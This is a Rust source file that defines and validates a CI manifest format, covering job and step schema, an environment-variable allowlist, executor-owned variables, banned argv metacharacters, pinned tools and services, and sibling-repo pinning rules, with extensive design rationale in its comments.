//! `.qontinui/ci.toml` manifest — the ONLY source of executed commands
//! (plan §4.1: coord's dispatch carries no commands; the manifest is read
//! from the checked-out tree at the dispatched SHA and validated strictly).
//!
//! Beyond commands the manifest also DECLARES what the dispatch needs
//! provisioned — sibling repos ([`CiSibling`]), tools ([`CiTool`]) and
//! ephemeral services ([`CiService`]).
//! Declarative rather than executable on purpose: an in-manifest
//! `git clone …` or `cargo install …` step would pass the argv rules below
//! today (no banned metacharacter, and the executor does not sandbox the
//! filesystem), but it would be **unpinned** — no SHA coordination with the
//! dispatched commit — and **uncleaned**, because cleanup removes only the
//! dispatch-scoped directory. A declaration is pinnable and auditable; a
//! clone step is neither. The Actions lane reached the same conclusion
//! independently and now machine-enforces it
//! (`.github/workflows/forbid-sibling-clone.yml`).
//!
//! [`CiService`] extends that rule to containers, where it binds hardest: an
//! image reference is the container world's URL, and a manifest that could
//! supply one could make the runner pull an arbitrary payload from an
//! arbitrary registry and RUN it as a listening server on a user's machine.
//! So a service is NAMED from a closed registry ([`crate::services`]) and its
//! version PINNED, exactly like a tool.

use serde::Deserialize;
use std::collections::BTreeMap;

use crate::host_sizing::HostSizing;

/// Default per-step timeout (1h) when a step does not specify one.
pub const DEFAULT_STEP_TIMEOUT_SECS: u64 = 3_600;
/// Hard cap on any step's timeout (2h) — a larger value is a validation
/// error, not a clamp, so authors see the limit instead of silently losing
/// budget.
pub const MAX_STEP_TIMEOUT_SECS: u64 = 7_200;

/// Env vars a step may set. Deliberately a tight allowlist of build-tuning
/// knobs: nothing PATH/CARGO_HOME-class that could redirect binary or
/// toolchain resolution on the host.
///
/// THIS IS A SECURITY BOUNDARY. Every entry is justified individually below;
/// there is no batch approval. The test `env_outside_allowlist_rejected`
/// pins the classes that must never be added.
const ENV_ALLOWLIST: &[&str] = &[
    "RUSTFLAGS",
    "RUST_BACKTRACE",
    "RUST_LOG",
    "CARGO_INCREMENTAL",
    "CARGO_TERM_COLOR",
    "NODE_OPTIONS",
    "NODE_ENV",
    // NOT `CI`: the executor exports `CI=true` itself (executor.rs
    // `DispatchEnv`), so a manifest value would be silently overridden — it
    // is listed in EXECUTOR_OWNED_ENV instead.
    "QONTINUI_DISABLE_KEYCHAIN",
    // ── Added for Actions-lane parity. Each entry below is set by a LIVE
    // gate step in one of the two Actions workflows this lane must agree
    // with; nothing was added speculatively.
    //
    // `qontinui-runner/.github/workflows/ci.yml` sets this on its Rust test
    // step. It selects the runner's own no-database test mode. Product
    // feature flag, same class as QONTINUI_DISABLE_KEYCHAIN above: it cannot
    // influence which binary or toolchain resolves. Without it the runner's
    // own `.qontinui/ci.toml` cannot reach parity with its Actions gate.
    "QONTINUI_ALLOW_NO_DB",
    // `qontinui-coord/.github/workflows/ci.yml` sets `CARGO_PROFILE_TEST_DEBUG=0`
    // on its db-test job. It is a cargo PROFILE override — it lowers the
    // debuginfo emitted into test binaries — so it changes the footprint of
    // the artifacts, never the resolution of a program. That footprint is
    // exactly the thing a small host runs out of, so a manifest must be able
    // to trade backtrace quality for headroom the way the Actions lane does.
    "CARGO_PROFILE_TEST_DEBUG",
    //
    // ── NOTHING WAS ADDED FOR THE NODE/PYTHON REGISTRY ENTRIES ───────────
    //
    // Opening the tool registry to node/npm and to Python packages
    // (`ci_node::tools`) raised the obvious question of whether that ecosystem
    // needs its own keys here — `POETRY_*`, `npm_config_*`, `PIP_*`,
    // `PYTHONPATH`. The answer is NO, on two independent grounds, and it is
    // recorded rather than left as an absence.
    //
    // 1. THE EXISTING BAR IS NOT MET. Every entry above is set by a LIVE gate
    //    step in an Actions workflow this lane must agree with; nothing was
    //    added speculatively. Re-checked 2026-08-18 across
    //    qontinui/.github/workflows, qontinui-web/.github/workflows,
    //    qontinui-schemas/.github/workflows and qontinui-runner/.github/
    //    workflows: not one `POETRY_*`, `npm_config_*`, `NPM_*` or `PIP_*`
    //    variable is set by any step. The poetry jobs are plain
    //    `poetry install` / `poetry run …`; the node jobs are plain
    //    `pnpm …`. Adding a key "because the ecosystem has one" is exactly the
    //    batch approval this boundary forbids.
    //
    // 2. THE ONES THAT WOULD MATTER ARE THE FORBIDDEN CLASS ANYWAY.
    //    `npm_config_prefix`, `npm_config_cache`, `PIP_TARGET`,
    //    `PIP_INDEX_URL`, `POETRY_VIRTUALENVS_PATH` and `PYTHONPATH` all
    //    redirect where a tool RESOLVES or INSTALLS things — the same class as
    //    PATH, CARGO_HOME and LD_PRELOAD, which this list exists to keep out
    //    of a manifest's hands. The provisioned tool's own layout is owned by
    //    the executor, the way it already owns PATH and CARGO_TARGET_DIR: the
    //    registry installs into a version-keyed cache and puts exactly that
    //    directory on the front of PATH. A manifest that could re-point the
    //    prefix could un-provision the tool it just declared.
    //
    // A project's dependency install stays a STEP (`npm ci`, `poetry
    // install`), which needs no env at all — it is repo-scoped and
    // lockfile-pinned. `NODE_OPTIONS`/`NODE_ENV`/`CI` above already cover what
    // those steps legitimately tune. The test
    // `ecosystem_env_still_outside_the_allowlist` pins this decision.
    //
    // ── NOTHING WAS ADDED FOR SERVICE CONNECTIONS EITHER ─────────────────
    //
    // `[[services]]` gives a step a database and a cache, which it obviously
    // has to reach. That did NOT widen this list: every connection variable
    // (`DATABASE_URL`, the libpq `PG*` family, `REDIS_URL`/`REDIS_HOST`/
    // `REDIS_PORT`) is EXECUTOR-OWNED and rejected via
    // `services::kind_exporting` instead. The reason is not stylistic — a
    // manifest *could not* write those values if it wanted to: the port is
    // assigned at dispatch
    // time by the kernel (a user's machine may already run Postgres on 5432),
    // and the password is generated per dispatch precisely so that no
    // committed file ever contains one. A manifest key that can only ever hold
    // a wrong value is worse than no key.
    //
    // ── ADDED FOR THE DATABASE-BACKED SUITE THIS PHASE UNBLOCKS ──────────
    //
    // Each of the four below is set by a LIVE gate step — qontinui-web's
    // `backend-ci.yml` `test` job, "Run tests with coverage", the very job
    // `[[services]]` exists to make expressible — and each is app
    // configuration for the dispatched repo's own test process. None can
    // influence which binary or toolchain resolves on the host, which is the
    // class this boundary exists to keep out (PATH, CARGO_HOME, LD_PRELOAD,
    // npm_config_prefix, PYTHONPATH — all still rejected, pinned by
    // `ecosystem_env_still_outside_the_allowlist`).
    //
    // Selects the app's test configuration branch.
    "TESTING",
    // Names the app's config profile (`development`). A string the app reads,
    // not a path anything resolves through.
    "ENVIRONMENT",
    // The app's session-signing key. Test-only by construction: the Actions
    // step's value is the literal
    // `test-secret-key-for-testing-only-minimum-32-characters-long`, and a
    // manifest is a committed file — anything written here is public by
    // definition and must be a throwaway. Allowlisted because the suite
    // refuses to boot without one, NOT because a manifest is a place for
    // secrets.
    "SECRET_KEY",
    // Feature flag for the app's redis client. Paired with a `[[services]]`
    // redis entry, whose CONNECTION values stay executor-owned.
    "REDIS_ENABLED",
];

/// Env vars the EXECUTOR owns and exports itself. A step setting one of
/// these would be silently overridden (the executor's value wins — see
/// `executor::run_step`), so they are rejected at validation with a message
/// naming the manifest key that actually controls them. Rejecting is
/// strictly better than allowlisting-then-ignoring: a cap that looks set but
/// is not is how `--test-threads 4` ended up smuggled through argv.
const EXECUTOR_OWNED_ENV: &[(&str, &str)] = &[
    ("CARGO_BUILD_JOBS", "[limits].cargo_build_jobs"),
    ("RUST_TEST_THREADS", "[limits].test_threads"),
    ("NEXTEST_TEST_THREADS", "[limits].test_threads"),
    (
        "CARGO_TARGET_DIR",
        "the executor's per-repo CI target dir (not settable)",
    ),
    ("CI", "nothing: the executor always exports CI=true"),
    // ── Model access (plan `2026-10-13-ci-node-runs-model-dependent-eval-steps`).
    // The broker's address, its per-dispatch capability and the shim that
    // speaks to it are minted per dispatch and handed only to `model = true`
    // steps; a refusal reason replaces them when access was withheld. A
    // manifest could only ever hold a wrong (or a stolen) value for any of
    // them.
    (
        "QONTINUI_CI_MODEL_CMD",
        crate::model::declaration::MODEL_POINTER,
    ),
    (
        "QONTINUI_CI_MODEL_URL",
        crate::model::declaration::MODEL_POINTER,
    ),
    (
        "QONTINUI_CI_MODEL_TOKEN",
        crate::model::declaration::MODEL_POINTER,
    ),
    (
        "QONTINUI_CI_MODEL_REFUSED",
        crate::model::declaration::MODEL_POINTER,
    ),
    (
        "QONTINUI_CI_DISPATCH_ID",
        "nothing: the executor always exports it",
    ),
    // The executor SETS this for every step to an empty per-dispatch
    // directory, so an un-brokered `claude` inside a step starts with no login
    // instead of falling back to the owner's default config dir (D11).
    (
        "CLAUDE_CONFIG_DIR",
        "nothing: the executor sets it to an empty per-dispatch directory for every step; \
         declare [model] and set `model = true` on the step to use a model",
    ),
    // The run-outcomes output file (plan
    // `2026-10-13-ci-node-forwards-run-outcomes-into-the-dispatch-result` F1).
    // It sits outside the worktree and is created empty per dispatch, so a
    // manifest pointing it anywhere else could only make a committed file
    // read as this run's numbers.
    (
        crate::outcomes::RUN_OUTCOMES_ENV,
        "the executor's run-outcomes output path (not settable)",
    ),
    // NOTE: the SERVICE connection variables (`DATABASE_URL`, the libpq `PG*`
    // family, `REDIS_URL`/`REDIS_HOST`/`REDIS_PORT`) are executor-owned too,
    // but they are not restated here — they are derived from
    // `services::kind_exporting`, so a new export closes the manifest side
    // automatically instead of relying on someone remembering this list.
];

/// Shell metacharacters banned from command argv tokens. Commands are
/// executed as argv (never a shell string), but on Windows a `.cmd` shim
/// (pnpm) requires a `cmd.exe /C` respawn where these would become live —
/// banning them keeps that fallback injection-safe.
const ARGV_BANNED_CHARS: &[char] = &['&', '|', '<', '>', '^', '"', '\n', '\r', '\0', '%'];

/// Upper bound on declared siblings/tools per manifest. Not a security
/// property — a legibility one: a manifest needing more than this has a
/// layout problem the executor should not paper over.
const MAX_PROVISIONED_ENTRIES: usize = 8;

/// The manifest exactly as written, before validation. Private: every consumer
/// reads the validated, version-erased [`CiManifest`], never this.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawManifest {
    /// Manifest schema version — 1 or 2.
    version: u32,
    /// v1 only: the one job's steps.
    #[serde(default)]
    steps: Vec<CiStep>,
    /// v1 only: the one job's services. In v2 services are per job.
    #[serde(default)]
    services: Vec<CiService>,
    /// v2 only.
    #[serde(default)]
    jobs: Vec<RawJob>,
    #[serde(default)]
    limits: CiLimits,
    #[serde(default)]
    siblings: Vec<CiSibling>,
    #[serde(default)]
    tools: Vec<CiTool>,
    #[serde(default)]
    canonical: Option<CiCanonical>,
    #[serde(default)]
    repair: Vec<CiRepair>,
    #[serde(default)]
    ci_readers: Vec<CiReader>,
    /// Top-level in both versions: one per-dispatch budget. A job-level
    /// `[model]` stays a `deny_unknown_fields` refusal on [`RawJob`].
    #[serde(default)]
    model: Option<crate::model::declaration::RawModelDeclaration>,
}

/// One `[[jobs]]` entry as written.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawJob {
    name: String,
    #[serde(default)]
    os: OsSpec,
    #[serde(default)]
    needs: Vec<String>,
    #[serde(default)]
    schedule: Option<String>,
    #[serde(default)]
    services: Vec<CiService>,
    #[serde(default)]
    limits: Option<CiLimits>,
    steps: Vec<CiStep>,
}

/// An operating system a job runs on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Os {
    /// Any host. The default, and exclusive: it cannot be listed beside a
    /// named OS.
    Any,
    Linux,
    Windows,
    Macos,
}

impl Os {
    pub fn as_str(self) -> &'static str {
        match self {
            Os::Any => "any",
            Os::Linux => "linux",
            Os::Windows => "windows",
            Os::Macos => "macos",
        }
    }

    /// The OS this process runs on, or `None` on one no job can name.
    pub fn current() -> Option<Os> {
        match std::env::consts::OS {
            "linux" => Some(Os::Linux),
            "windows" => Some(Os::Windows),
            "macos" => Some(Os::Macos),
            _ => None,
        }
    }
}

/// `os = "linux"` or `os = ["linux", "windows"]` (a matrix: one run per OS).
#[derive(Debug, Clone, Deserialize)]
#[serde(untagged)]
enum OsSpec {
    One(Os),
    Matrix(Vec<Os>),
}

impl Default for OsSpec {
    fn default() -> Self {
        OsSpec::One(Os::Any)
    }
}

/// The validated, version-erased manifest every consumer reads.
///
/// A v1 manifest (one flat `[[steps]]` list) reads as exactly one job named
/// [`crate::dispatch::DEFAULT_JOB`] that carries the top-level steps and
/// services. A v2 manifest declares `[[jobs]]`. Either way consumers see only
/// [`CiManifest::jobs`].
///
/// `[[siblings]]`, `[[tools]]`, `[limits]` and `[canonical]` stay TOP-LEVEL in
/// both versions. Siblings above all: coord's allocate lane
/// (`qontinui-coord` `ci_siblings.rs`) reads top-level `[[siblings]]` with a
/// reader that is lenient about every other key, so moving them under a job
/// would make it fail open to "no siblings" with no error — and every
/// allocated worktree would lose its sibling checkouts. Siblings and tools are
/// a property of the checkout and the dispatch workspace, not of a job.
///
/// # Land order: executor first, manifests after
///
/// `deny_unknown_fields` and the version check mean a `version = 2` manifest is
/// a hard refusal on any executor built before v2 — a dispatch failure on a
/// user's machine. Roll the executor out first and land v2 manifests after,
/// exactly as `[canonical]`, `[[tools]]` and `[[siblings]]` each landed.
///
/// And a second precondition for a v2 manifest with no job named `ci`: coord
/// must send `job` on its dispatches. A dispatch that names no job runs the
/// default `ci` job; when a v2 manifest declares none, the executor reports
/// `cancelled` (`job_not_declared`) rather than red, so such a manifest is
/// safe to land early — but none of its jobs RUN on the coord lane until coord
/// names them.
#[derive(Debug, Clone)]
pub struct CiManifest {
    /// `1` or `2`, kept for logs and reporting only.
    pub schema_version: u32,
    /// Topologically ordered by `needs` (declaration order among peers); never
    /// empty.
    pub jobs: Vec<CiJob>,
    /// Caps every job inherits unless it declares its own `limits`.
    pub limits: CiLimits,
    /// Sibling repos to materialise alongside the dispatched worktree so
    /// relative path-deps (`../qontinui-schemas/rust`) resolve.
    pub siblings: Vec<CiSibling>,
    /// Tools the executor must supply on the step PATH.
    pub tools: Vec<CiTool>,
    /// The canonical-configuration requirement, if this repo has one. Absent
    /// (the default) means the dispatch makes no claim about the box's
    /// toolchains and none is checked.
    pub canonical: Option<CiCanonical>,
    /// Mechanical repairs coord's CI-repair lane may run for this repo (plan
    /// `2026-09-24-coord-deterministic-ci-repair-lane` §5.1, Phase 2). Top-level
    /// in both versions. The executor PARSES and VALIDATES these, so a repo can
    /// declare them without failing every dispatch on `deny_unknown_fields`.
    /// It never EXECUTES one: a repair runs in the repo's own
    /// `coord-repair.yml` workflow, and coord alone writes the result.
    pub repair: Vec<CiRepair>,
    /// Repos whose CI may READ this repo through coord's OIDC broker
    /// (`POST /coord/ci/repo-read-token`, plan
    /// `2026-10-10-repo-onboarding-is-agent-actionable-end-to-end` Phase 4).
    /// Top-level in both versions. The grant is honoured by coord from this
    /// repo's DEFAULT-branch tree in its canonical mirror, never from a PR
    /// head. The executor PARSES and VALIDATES the table so a repo can declare
    /// it without failing every dispatch on `deny_unknown_fields`; it never
    /// acts on it.
    pub ci_readers: Vec<CiReader>,
    /// The `[model]` declaration: the models `model = true` steps may call
    /// through the dispatch's broker, and the per-dispatch budget they share.
    /// `None` when the repo declares none — then no step may set `model`.
    pub model: Option<crate::model::declaration::ModelDeclaration>,
}

/// One declared cross-repo CI reader: "the CI of `repo` may check this repo
/// out, read-only".
///
/// # Land order: executor first, declarations after
///
/// Same coupling as `[[repair]]`, `[canonical]` and `[[siblings]]`: a
/// `[[ci_readers]]` block is a hard parse error on any executor built before this
/// field existed, so this lands and rolls out before any repo declares one.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiReader {
    /// The consumer repo: a bare `name` (same owner as this repo) or
    /// `owner/name`. Coord resolves it against the tenant's repos; the executor
    /// only checks its shape.
    ///
    /// A grant is to the consumer REPO, not to a workflow or a branch: every
    /// ref and event of the consumer is admitted, so anyone who can push a
    /// workflow to the consumer inherits read access to this repo.
    pub repo: String,
    /// Admit the consumer's `pull_request_target` runs too. OFF by default:
    /// that event runs with the base repo's identity on code a fork can
    /// influence, so coord refuses it unless the entry opts in here.
    #[serde(default)]
    pub allow_pull_request_target: bool,
}

/// One declared repair.
///
/// # Land order: executor first, declarations after
///
/// Same coupling as `[canonical]`, `[[tools]]` and `[[siblings]]`: a
/// `[[repair]]` block on a repo is a hard parse error on any executor built
/// before this field existed, so this lands and rolls out before any repo
/// declares one.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiRepair {
    /// The CI step name coord's trigger matches — the ONLY string the lane
    /// compares against a failing run (no log grep). It names a step of the
    /// repo's GitHub Actions job (what coord reads from the run's jobs), NOT
    /// a step of this manifest, so it is not cross-checked here.
    pub step: String,
    /// `format` or `regen` — see [`RepairKind`].
    pub kind: RepairKind,
    /// Argv that performs the repair. Never a shell string.
    pub command: Vec<String>,
    /// Repo-relative globs the repair may change. A patch touching anything
    /// else is refused by coord.
    pub allowed_paths: Vec<String>,
    /// Argv whose exit 0 on the patched tree is the verifier.
    pub check: Vec<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum RepairKind {
    /// Formatter / import-order only.
    Format,
    /// Regenerate a checked-in artifact.
    Regen,
}

/// One job: a named, ordered list of steps that runs as one dispatch in its
/// own fresh checkout.
///
/// Jobs share NO workspace. `needs` orders and gates them (a red upstream job
/// skips the downstream one); it never passes files between them.
#[derive(Debug, Clone)]
pub struct CiJob {
    /// `^[a-z0-9][a-z0-9-]{0,47}$`, unique. The job's identity everywhere:
    /// `qontinui-ci run --job <name>`, the check run `qontinui-ci / <name>`.
    pub name: String,
    /// `[Os::Any]`, or the explicit set (more than one is a matrix).
    pub os: Vec<Os>,
    /// Jobs that must succeed before this one runs.
    pub needs: Vec<String>,
    /// A 5-field UTC cron expression. A job with a schedule runs ONLY on it:
    /// never for a pull request or a merge candidate, never a merge gate.
    pub schedule: Option<String>,
    /// Ephemeral services (a database, a cache) this job's steps need.
    /// Started before the first step, health-gated, destroyed with the run.
    pub services: Vec<CiService>,
    /// This job's own caps; `None` inherits [`CiManifest::limits`].
    pub limits: Option<CiLimits>,
    pub steps: Vec<CiStep>,
}

impl CiManifest {
    /// The job named `name`.
    pub fn job(&self, name: &str) -> Option<&CiJob> {
        self.jobs.iter().find(|j| j.name == name)
    }

    /// The jobs a pull-request or merge-candidate run executes — every job
    /// without a schedule.
    pub fn gate_jobs(&self) -> impl Iterator<Item = &CiJob> {
        self.jobs.iter().filter(|j| j.schedule.is_none())
    }

    /// The caps `job` runs under: its own `limits`, else the manifest's.
    pub fn limits_for<'a>(&'a self, job: &'a CiJob) -> &'a CiLimits {
        job.limits.as_ref().unwrap_or(&self.limits)
    }
}

/// The check-run context prefix every job reports under.
pub const CHECK_CONTEXT_PREFIX: &str = "qontinui-ci";

impl CiJob {
    /// Whether this job runs on a host of OS `os` — `None` being a host OS no
    /// job can name, which only an `any` job runs on.
    pub fn runs_on(&self, os: Option<Os>) -> bool {
        self.os.iter().any(|o| *o == Os::Any || Some(*o) == os)
    }

    /// The check-run contexts this job produces: `qontinui-ci / <name>`, or one
    /// `qontinui-ci / <name> (<os>)` per OS of a matrix.
    pub fn check_contexts(&self) -> Vec<String> {
        if self.os.len() > 1 {
            self.os
                .iter()
                .map(|o| format!("{CHECK_CONTEXT_PREFIX} / {} ({})", self.name, o.as_str()))
                .collect()
        } else {
            vec![format!("{CHECK_CONTEXT_PREFIX} / {}", self.name)]
        }
    }
}

/// "This build requires the box to be at the canonical configuration for these
/// toolchains."
///
/// # What this declares, and what it deliberately does NOT
///
/// It declares a **requirement**. It does not, and must not, grant permission
/// to satisfy that requirement by rewriting the owner's global toolchain — a
/// manifest is a file in someone else's repository, and converging a machine's
/// rustup/volta/pyenv installation is a far larger act than dropping a pinned
/// binary into a dispatch-scoped cache. The authority to converge lives on the
/// box, in `CiNodeSettings::canonical_converge`, default false.
///
/// With no authority and a drifted box the dispatch is **refused**, not run
/// anyway — see `ci_node::canonical` for why that arm was chosen over the
/// defensible alternative.
///
/// # Why toolchain NAMES and not a bare `required = true`
///
/// The `versions` section carries far more than toolchains: repo-derived keys
/// (`node_dep_*`, `python_dep_*`) that converge by pulling the repo rather than
/// by anything this runner could apply, an installed-package inventory digest,
/// a sibling-schemas stamp. Gating on the whole section being clean would make
/// the declaration unsatisfiable for reasons that have nothing to do with the
/// toolchain a build compiles with. Naming the toolchains keeps the requirement
/// exactly as wide as the build's real dependency — and keeps the blast radius
/// of a convergence exactly as wide as the declaration, since only the named
/// keys are ever passed to the apply.
///
/// # Land order: runner first, manifests after
///
/// `deny_unknown_fields` on the manifest means a manifest carrying a
/// `[canonical]` table is a **hard parse error** on any runner built before
/// this phase — the dispatch fails validation, on a required check, on a
/// user's machine, for a change that looks purely local. That is the same
/// coupling `[[tools]]` and `[[siblings]]` each had before theirs, and the fix
/// is the same one: roll the runner out first and land the manifests that
/// declare it after. It is deliberately NOT a compatibility shim — version
/// skew here is a sequencing problem, and a shim would only hide it.
///
/// The set is CLOSED: [`CANONICAL_TOOLCHAINS`], the keys a host's
/// convergence machinery has a version-manager cascade for, so a manifest can
/// never name a key no machine could converge.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiCanonical {
    /// Toolchain keys — any of `node`, `python`, `rustc`.
    pub toolchains: Vec<String>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiStep {
    pub name: String,
    /// Argv vector — `["cargo", "test"]`, NEVER a shell string.
    pub command: Vec<String>,
    /// Extra env for this step. Keys must be in the allowlist.
    #[serde(default)]
    pub env: BTreeMap<String, String>,
    /// Per-step timeout; default [`DEFAULT_STEP_TIMEOUT_SECS`], max
    /// [`MAX_STEP_TIMEOUT_SECS`].
    pub timeout_secs: Option<u64>,
    /// Repo-relative working dir (e.g. `src-tauri`). Must not escape the
    /// worktree — validated structurally here AND canonicalize+prefix-checked
    /// at execution time.
    pub working_dir: Option<String>,
    /// Whether this step gets model access (`QONTINUI_CI_MODEL_*`). Requires
    /// a top-level `[model]`; default `false`.
    #[serde(default)]
    pub model: bool,
}

/// How a sibling's commit is chosen.
///
/// Every variant is the GitHub Actions lane's rule, not a third one. That
/// rule lives in `.github/actions/checkout-sibling/action.yml` (Phase A
/// landed as `a543cc7e1`/#984; Phase B is PR #1008; the recorded pin is
/// #1158) and the two lanes must agree on which sibling tree a given change
/// compiles against — otherwise "parity" means nothing.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum SiblingPin {
    /// The Actions rule for a sibling `.github/sibling-pins.conf` does not
    /// list: the sibling tree is the **declared adaptation PR** — the coord dep edge (`coord:downstream-of=` on the
    /// dispatched PR, or `coord:upstream-of=` on a sibling PR) that the pair
    /// already has to declare for merge ordering — pinned to that PR's head
    /// SHA. A branch NAME is not an identity: it cannot be checked for having
    /// a pull request, a reviewer, a current base, or any base at all, and
    /// the identical name-matching mechanism was exploited in production on
    /// 2026-07-28 (a consumer gate went green against a branch with no PR).
    ///
    /// With no declaration — and, per the Actions action's property 3, with
    /// no pull request at all — this resolves to [`CiSibling::branch`],
    /// which is the action's answer only for a sibling the pin file does not
    /// list; for a listed one [`SiblingPin::PinFile`] is the action's rule.
    /// The
    /// CI-node lane dispatches `refs/heads/merge-candidate/<proposal_id>`
    /// pushes, which is exactly the event class the Actions action resolves
    /// to the default branch WITHOUT an API call, and for the same reason:
    /// coord pushes the SAME candidate ref into every repo of a multi-repo
    /// proposal, so keying off the ref name would compile against a tree that
    /// is force-pushed and deleted as the proposal resolves.
    #[default]
    DeclaredAdaptation,
    /// Always the tip of [`CiSibling::branch`]; declarations are never read.
    /// For siblings that are not part of an adaptation pair — a repo consumed
    /// as a published artifact (e.g. an OpenAPI spec source) rather than
    /// co-evolved with the dispatched repo, and for which no adaptation-PR
    /// protocol exists.
    DefaultBranch,
    /// The Actions rule in full, INCLUDING its lowest-priority answer: when
    /// no declaration resolves, the commit recorded for this sibling in
    /// `.github/sibling-pins.conf` ([`crate::sibling::SIBLING_PIN_FILE`]) —
    /// the manifest `checkout-sibling` reads through its `pin-file` input and
    /// the `sibling pin bump` workflow keeps current — rather than the tip of
    /// [`CiSibling::branch`]. A declared adaptation still outranks the pin,
    /// exactly as in the action, so cross-repo pairs still land.
    ///
    /// This is what stops the CI-node lane floating where the Actions lane
    /// does not. A floating checkout let a sibling land red this repo's
    /// `main` and hold the merge train for 5h+ on 2026-08-20 with no runner
    /// commit involved; #1158 pinned the Actions lane, and until this variant
    /// existed `.qontinui/ci.toml` could only DECLARE the divergence.
    ///
    /// Stricter than the action in two places, on purpose: the action floats a
    /// sibling that is simply not listed (its pin is opt-in per entry, and the
    /// file is the only place that opt-in can live), whereas this variant IS
    /// the opt-in, so a manifest that lacks the entry — or no manifest at all
    /// — is a hard error rather than a silent float. Float on purpose by
    /// writing [`SiblingPin::DefaultBranch`], where a reader can see it.
    PinFile,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiSibling {
    /// `owner/name`. The owner is REQUIRED here (unlike coord's dep-edge
    /// grammar) because this value is turned into a clone URL, and inferring
    /// an owner for a network fetch is exactly the kind of guess that ends up
    /// pointing at somebody else's repository.
    pub repo: String,
    #[serde(default)]
    pub pin: SiblingPin,
    /// Branch used when no adaptation is declared, and the only source under
    /// [`SiblingPin::DefaultBranch`].
    #[serde(default = "default_sibling_branch")]
    pub branch: String,
    /// Follow a declaration that orders the sibling AFTER this side.
    ///
    /// OFF by default, and the default is the safety property. A dep-edge
    /// label names the pair; its direction names the merge order. When the
    /// sibling LEADS, its tree is what this repo's `main` will contain by the
    /// time this change lands, so compiling against it predicts main. When the
    /// sibling TRAILS, it does not: following the declaration would compile
    /// against a tree that is not main yet and will not be until AFTER this
    /// change lands. A step that mis-declared the direction would then go
    /// green here and red `main` on landing — the exact vacuous green the
    /// declared-adaptation rule exists to prevent, arriving from the other
    /// side.
    ///
    /// Turn it on ONLY for a step whose question is genuinely about the PAIR
    /// rather than about what main will look like: a codegen-drift check,
    /// which asks "do the sibling's checked-in artifacts match what this tree
    /// generates" and must therefore read the paired tree in EITHER order. A
    /// compile step must leave this off.
    #[serde(default)]
    pub accept_trailing_sibling: bool,
}

fn default_sibling_branch() -> String {
    "main".to_string()
}

/// A tool the runner must place on the step PATH.
///
/// NOTE what is deliberately absent: a URL. The manifest names a tool from a
/// closed registry ([`crate::tools`]) and pins its version; it cannot point
/// the runner at an arbitrary download. That is a strictly stricter contract
/// than the argv rules — a repo can already run whatever it likes as a step,
/// but it must not be able to make the RUNNER fetch and cache an arbitrary
/// binary under a name that later steps resolve implicitly.
///
/// # Why this is still a flat `{name, version}` pair
///
/// Opening the registry to node raised the question of whether this needs a
/// shape for "a runtime PLUS its package manager" — `node 22` *with* `npm`.
/// It does not, and the decision is deliberate rather than inherited:
/// **npm's version is a property of the node release, not an independently
/// pinnable thing**, so a second version field would be a knob with nothing on
/// the other end (`actions/setup-node` behaves the same way). The
/// runtime-plus-ecosystem shape therefore lives in the REGISTRY — see
/// `ci_node::tools::Installer::PrebuiltTree`'s `companions`, which are checked
/// to exist and to run at provisioning time and whose versions are logged.
///
/// Keeping this pair flat also keeps `deny_unknown_fields` meaningful: every
/// key a manifest may write here is one of exactly two, and any third is a
/// hard parse error rather than a silently ignored hint.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiTool {
    pub name: String,
    /// Exact version, e.g. `0.9.98`. `latest` is not accepted: an unpinned
    /// tool makes two dispatches of the same commit incomparable, and the
    /// version is also the cache key.
    pub version: String,
}

/// An ephemeral service the dispatch needs — a database, a cache — started in
/// a container before the first step and destroyed with the dispatch.
///
/// NOTE what is deliberately absent, and it is the same absence [`CiTool`]
/// has: an IMAGE. The manifest names a curated entry from the closed registry
/// in [`crate::services`] and pins its version; it cannot point the runner at
/// an arbitrary image, an arbitrary registry, a port, a volume, a command or a
/// set of container flags. A repo can already run whatever it likes as a step;
/// what it must not be able to do is make the RUNNER pull an arbitrary payload
/// and run it as a listening server on a contributor's machine.
///
/// Credentials are absent for a second reason: the runner GENERATES them per
/// dispatch. A manifest is a committed file, so a password field here would be
/// a password on GitHub, and a fixed one would be a password on every
/// contributor's loopback interface.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiService {
    /// Registry entry name, e.g. `postgres-pgvector`.
    pub name: String,
    /// Image tag, e.g. `pg16`. Must name a version: a floating tag
    /// (`latest`, `stable`, a bare `alpine`) makes two dispatches of one
    /// commit incomparable, exactly as it does for a tool.
    pub version: String,
    /// Optional `sha256:…` image digest. A tag is a MUTABLE pointer — the
    /// same tag can be re-pushed at any time — so this is the only true pin,
    /// and it wins over `version` when both are present.
    #[serde(default)]
    pub digest: Option<String>,
}

/// Caps the executor exports to every step.
///
/// A value here is a **CEILING, not an override**: the effective cap is
/// `min(manifest value, host-derived value)`. Both parties know something the
/// other does not — the manifest author has measured this workload's cost per
/// token, the runner has measured this host — and taking the minimum honours
/// both while being able to exceed neither. Omitting a key means "size me from
/// the host", which is what a manifest should do unless it has a measurement.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CiLimits {
    /// Ceiling on `CARGO_BUILD_JOBS`.
    pub cargo_build_jobs: Option<u32>,
    /// Ceiling on the test-process/thread count. Exported as BOTH
    /// `RUST_TEST_THREADS` (libtest) and `NEXTEST_TEST_THREADS` (nextest) so
    /// the cap holds whichever harness a step uses — the Actions lane caps
    /// both for the same reason.
    pub test_threads: Option<u32>,
}

impl CiStep {
    pub fn effective_timeout_secs(&self) -> u64 {
        self.timeout_secs.unwrap_or(DEFAULT_STEP_TIMEOUT_SECS)
    }
}

